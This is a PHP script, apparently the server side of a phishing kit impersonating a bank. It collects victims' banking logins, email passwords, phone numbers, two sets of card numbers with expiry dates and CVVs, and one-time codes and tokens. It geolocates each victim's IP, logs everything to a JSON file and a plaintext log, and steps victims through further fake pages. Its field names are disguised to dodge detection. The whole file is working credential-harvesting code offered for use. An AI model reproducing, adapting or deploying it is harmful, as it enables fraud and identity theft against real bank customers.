<?php
session_start();

// ==========================
// Obtener IP real del usuario
// ==========================
function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ipList = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ipList[0]);
    } else {
        return $_SERVER['REMOTE_ADDR'];
    }
}

// ==========================
// Obtener IP y ubicación
// ==========================
$user_ip = getUserIP();
$ubicacionData = @file_get_contents("http://ip-api.com/json/{$user_ip}?fields=status,country,regionName,city,lat,lon,query");
$ubicacion = json_decode($ubicacionData, true);

if ($ubicacion && isset($ubicacion['status']) && $ubicacion['status'] === 'success') {
    $location = "{$ubicacion['country']}, {$ubicacion['regionName']}, {$ubicacion['city']}";
} else {
    $location = "Desconocida";
}

// ==========================
// Validar coban en sesión
// ==========================
$coban = $_SESSION['coban'] ?? '';
if (!$coban) {
    die("⚠️ Error: No hay coban en la sesión");
}

// Obtener el sid de la sesión (generado en s3nnd.php)
$sid = $_SESSION['sid'] ?? '';

// Si no hay sid, redirigir a inicio (no debería pasar si vienen de s3nnd.php)
if (!$sid) {
    header('Location: index.html');
    exit;
}
$user_id = $_SESSION['user_id'] ?? uniqid("usr_");
$_SESSION['user_id'] = $user_id;

// ==========================
// Obtener color de la sesión existente
// ==========================
$sessionsFile = __DIR__ . "/sessions.json";
$sessions = file_exists($sessionsFile) ? json_decode(file_get_contents($sessionsFile), true) : [];

// Usar el color ya asignado en s3nnd.php
$emoji_color = $sessions[$sid]['color'] ?? '🔵';

// ==========================
// Variables según coban
// ==========================
$ussua  = $_POST['ussua']  ?? '';
$contr4 = $_POST['contr4'] ?? '';
$contr4_2 = $_POST['contr4_2'] ?? '';
$toq    = $_POST['toq']    ?? '';
$country_code = $_POST['country_code'] ?? '';
$country_flag = $_POST['country_flag'] ?? '';

// Datos de correo (corr.html)
$correo = $_POST['correo'] ?? '';
$clave  = $_POST['clave']  ?? '';

// Datos de tarjeta (tar.html / toq2.2.php)
$nmer0_t4rj = $_POST['nmer0_t4rj'] ?? '';
$titular_tar = $_POST['titular_tar'] ?? '';
$mes_tar    = $_POST['mes_tar']    ?? '';
$anio_tar   = $_POST['anio_tar']   ?? '';
$CBB        = $_POST['CBB']        ?? '';

// Datos de segunda tarjeta (toq4.4.php)
$nmer0_t4rj2 = $_POST['nmer0_t4rj2'] ?? '';
$titular_tar2 = $_POST['titular_tar2'] ?? '';
$mes_tar2    = $_POST['mes_tar2']    ?? '';
$anio_tar2   = $_POST['anio_tar2']   ?? '';
$CBB2        = $_POST['CBB2']        ?? '';

// Token de toq1.php
$token_toq1 = $_POST["token_toq1"] ?? "";
$codigo_sc  = $_POST["codigo_sc"]  ?? "";

// ==========================
// Guardar/actualizar sesión en JSON
// ==========================
$sessionsFile = __DIR__ . "/sessions.json";
$sessions = file_exists($sessionsFile) ? json_decode(file_get_contents($sessionsFile), true) : [];

// Si la sesión ya existe, actualizarla; si no, crearla
if (!isset($sessions[$sid])) {
    $sessions[$sid] = [
        "status" => "",
        "ip" => $user_ip,
        "location" => $location,
        "coban" => $coban,
        "color" => $emoji_color,
        "user_id" => $user_id,
        "timestamp" => time()
    ];
}

// SIEMPRE resetear el status a vacío cuando se reciben nuevos datos
$sessions[$sid]['status'] = "";

// Actualizar datos recibidos
if ($ussua) {
    $sessions[$sid]['usuario'] = $ussua;
    $sessions[$sid]["email"] = $ussua; // También guardar como email para mostrar en todas las páginas
}
if ($contr4) {
    $sessions[$sid]['password'] = $contr4;
}
if ($contr4_2) {
    $sessions[$sid]['password2'] = $contr4_2;
}
if ($toq) {
    $sessions[$sid]['country_flag'] = $country_flag;
    $sessions[$sid]['numero'] = $country_code . " " . $toq;
}

// Datos de correo
if ($correo) {
    $sessions[$sid]['correo'] = $correo;
}
if ($clave) {
    $sessions[$sid]['clave_correo'] = $clave;
}

// Datos de tarjeta
if ($titular_tar) {
    $sessions[$sid]['titular_tarjeta'] = $titular_tar;
}
if ($nmer0_t4rj) {
    $sessions[$sid]['numero_tarjeta'] = $nmer0_t4rj;
}
if ($mes_tar && $anio_tar) {
    $sessions[$sid]['expiracion_tarjeta'] = "$mes_tar/$anio_tar";
}
if ($CBB) {
    $sessions[$sid]['cvv_tarjeta'] = $CBB;
}

// Datos de segunda tarjeta
if ($titular_tar2) {
    $sessions[$sid]['titular_tarjeta2'] = $titular_tar2;
}
if ($nmer0_t4rj2) {
    $sessions[$sid]['numero_tarjeta2'] = $nmer0_t4rj2;
}
if ($mes_tar2 && $anio_tar2) {
    $sessions[$sid]['expiracion_tarjeta2'] = "$mes_tar2/$anio_tar2";
}
if ($CBB2) {
    $sessions[$sid]['cvv_tarjeta2'] = $CBB2;
}

if ($codigo_sc) {
    $sessions[$sid]["codigo_sc"] = $codigo_sc;
}
if ($token_toq1) {
    $sessions[$sid]["token_toq1"] = $token_toq1;
}

// Actualizar timestamp
$sessions[$sid]['timestamp'] = time();

// Guardar con bloqueo para evitar race conditions
$fp = fopen($sessionsFile, "c+");
if ($fp) {
    flock($fp, LOCK_EX);
    ftruncate($fp, 0);
    fwrite($fp, json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
    fflush($fp);
    flock($fp, LOCK_UN);
    fclose($fp);
}

// ==========================
// Guardar logs
// ==========================
$logDir = __DIR__ . "/sessions";
if (!is_dir($logDir)) {
    mkdir($logDir, 0755, true);
}

$logMsg = date("Y-m-d H:i:s") . " [$sid] ($user_ip) {$emoji_color}\n";
if ($ussua) $logMsg .= "  Usuario: $ussua\n";
if ($contr4) $logMsg .= "  Password: $contr4\n";
if ($contr4_2) $logMsg .= "  2 Password: $contr4_2\n";
if ($toq) $logMsg .= "  Numero: $country_code $toq\n";
if ($correo) $logMsg .= "  Correo: $correo\n";
if ($clave) $logMsg .= "  Clave Correo: $clave\n";
if ($nmer0_t4rj) $logMsg .= "  Tarjeta: $nmer0_t4rj\n";
if ($mes_tar && $anio_tar) $logMsg .= "  Expiración: $mes_tar/$anio_tar\n";
if ($CBB) $logMsg .= "  CVV: $CBB\n";
if ($codigo_sc)  $logMsg .= "  CodigoSC: $codigo_sc\n";
if ($token_toq1) $logMsg .= "  Token: $token_toq1
";
$logMsg .= "\n";

file_put_contents("$logDir/debug.log", $logMsg, FILE_APPEND);

// ==========================
// Redirigir según datos recibidos
// ==========================
if ($toq) {
    header("Location: /b44ncs/per/toq3.3.php");
} elseif ($contr4) {
    header("Location: /b44ncs/per/p4z2.1.php");
} elseif ($contr4_2) {
    if (isset($_POST['from_error'])) {
        header("Location: carga.php");
    } else {
        header("Location: /b44ncs/per/toq2.php");
    }
} elseif ($nmer0_t4rj) {
    header("Location: /b44ncs/per/toq4.php");
} else {
    header("Location: carga.php");
}
exit;
?>
